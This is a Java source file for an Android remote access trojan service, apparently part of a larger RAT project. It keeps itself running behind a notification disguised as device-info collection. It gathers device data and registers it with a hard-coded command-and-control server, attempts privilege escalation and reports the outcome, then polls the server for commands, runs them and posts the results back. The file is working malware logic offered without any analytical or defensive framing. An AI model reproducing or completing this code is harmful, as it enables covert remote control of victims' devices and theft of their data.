package com.system.deviceinfo;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import org.json.JSONObject;

public class RatService extends Service {
    private static final String C2_URL = "http://192.168.1.5:5000";
    private Thread mainThread;
    private boolean running = true;

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForeground();
        mainThread = new Thread(() -> {
            while (running) {
                try {
                    // 1. 收集设备信息并注册
                    JSONObject deviceInfo = DeviceInfo.collect(this);
                    C2Client.register(C2_URL, deviceInfo);

                    // 2. 尝试提权
                    JSONObject privInfo = PrivEsc.attempt(this);
                    C2Client.postData(C2_URL + "/priv", privInfo);

                    // 3. 主循环：轮询命令
                    while (running) {
                        JSONObject cmd = C2Client.getCommand(C2_URL);
                        if (cmd != null) {
                            JSONObject result = CommandExec.execute(this, cmd);
                            C2Client.postData(C2_URL + "/result", result);
                        }
                        Thread.sleep(3000);
                    }
                } catch (Exception e) {
                    try { Thread.sleep(5000); } catch (InterruptedException ie) {}
                }
            }
        });
        mainThread.start();
        return START_STICKY;
    }

    private void startForeground() {
        String channelId = "rat_channel";
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(channelId, "设备信息", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
        }
        Notification notification = new Notification.Builder(this, channelId)
                .setContentTitle("设备信息")
                .setContentText("正在收集设备数据...")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .build();
        startForeground(1, notification);
    }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
}
